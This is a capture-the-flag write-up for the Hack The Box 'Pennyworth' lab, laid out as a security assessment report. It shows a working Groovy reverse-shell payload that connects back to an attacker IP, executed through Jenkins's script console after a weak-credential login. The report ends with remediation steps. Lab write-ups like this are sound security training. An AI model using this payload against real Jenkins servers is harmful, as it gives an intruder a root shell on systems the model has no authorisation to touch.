# Hack The Box — [Pennyworth]
## Security Assessment Report

### Metadata
- **Platform:** Hack The Box
- **Lab Type:** [Starting Point]
- **Operating System:** [Linux]
- **Difficulty:** [Very Easy]
- **Date Completed:** [06/17/26]
- **Author:** [Teal (Dalton Wright)]

---

### EXECUTIVE SUMMARY
**Risk Level:** [Critical]

**Overview:**
An unsecured admin web portal led to remote console execution from an attacking machine. Weak credentials gave access to a scripting portal that allowed the attacker to gain access to the Jenkins automation portal connected to the webserver.

**Primary Root Cause:** Weak access credentials and remote command execution as root user

---

### ATTACK PATH SUMMARY
1. **Reconnaissance:** Found open port 8080 running Jetty.
2. **Initial Access:** Exploited weak admin credentials via brute force $\rightarrow$ Obtained access to Jenkins automation dashboard.
3. **Privilege Escalation:** Identified ```/script``` subdirectory that allowed for groovy code to be executed on target machine console $\rightarrow$ Escalated to `root`.
4. **Objective:** Captured root flag.

---

### DETAILED WALKTHROUGH

#### 1. Enumeration & Reconnaissance
**Initial Scan:**
```bash
nmap -sV  [10.129.16.255]
```
**Findings & Analysis:**
- 8080: Jetty 

![PENNYWORTH_Nmap](Screenshots/PENYWORTH_Nmap.png)

#### 2. Exploitation (Initial Access)
**Vulnerability Identified: ** Weak Credentials **

**Methodology:**
1. Found script injection tool on Jenkins dashboard: Jenkins is an automation platform, so there had to be a way to execute scripts used in the automation process
2. Tested console output: ```def output = "ls -la".execute().text
println output```
3. Injected payload while listening on attacking machine to create reverse shell

**Payload Used:**
(Groovy)
```String host="10.10.16.27";
int port=443;
String cmd="/bin/sh";
Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();
Socket s=new Socket(host,port);
InputStream pi=p.getInputStream(),pe=p.getErrorStream(), si=s.getInputStream();
OutputStream po=p.getOutputStream(),so=s.getOutputStream();
while(!s.isClosed()){while(pi.available()>0)so.write(pi.read());while(pe.available()>0)so.write(pe.read());while(si.available()>0)po.write(si.read());so.flush();po.flush();Thread.sleep(50);try {p.exitValue();break;}catch (Exception e){}};p.destroy();s.close();
```
**Result:** Received reverse shell on port 443 as user `root`

![PENNYWORTH_root_access](Screenshots/PENNYWORTH_root_access.png)

#### 3. Privilege Escalation

- After reverse proxy established, root access achieved, so no further privelege escalation necessary.
- Flag obtained.

![PENNYWORTH_flag](Screenshots/PENNYWORTH_flag.png)

---

### REMEDIATION 
- Enforce a stricter credential policy, especially on services that allow for remote command execution.
- If services such as Jenkins is need in production, then attach to a user account that does not have root or sudo level access.
- Establish web communications via encrypted channel using HTTPS on port 443, instead of HTTP on port 8080. This will help mitigate a man-in-the-middle attack surface.

---

### LESSONS LEARNED
- **Technical Takeaway:** Jenkins uses groovy scripting language and can be used to execute remote commands to the terminal.
- **Strategic Takeaway:** The attack pattern incorporated a few different techinques, such as enumeration, subdomain discovery, bruteforce, and remote command execution.[
- **Mistakes/Pivot Points:** I should have enumerated the subdirectories of the webpage to find the ```/script``` subdirectory faster. Also, while certain linux commands were possible to execute, establishing the reverse proxy with bash scripting did not work, as ```/dev/tcp/``` was disabled. I had to have the correct groovy script generated for me, as I was not familiar with that language before this lab.
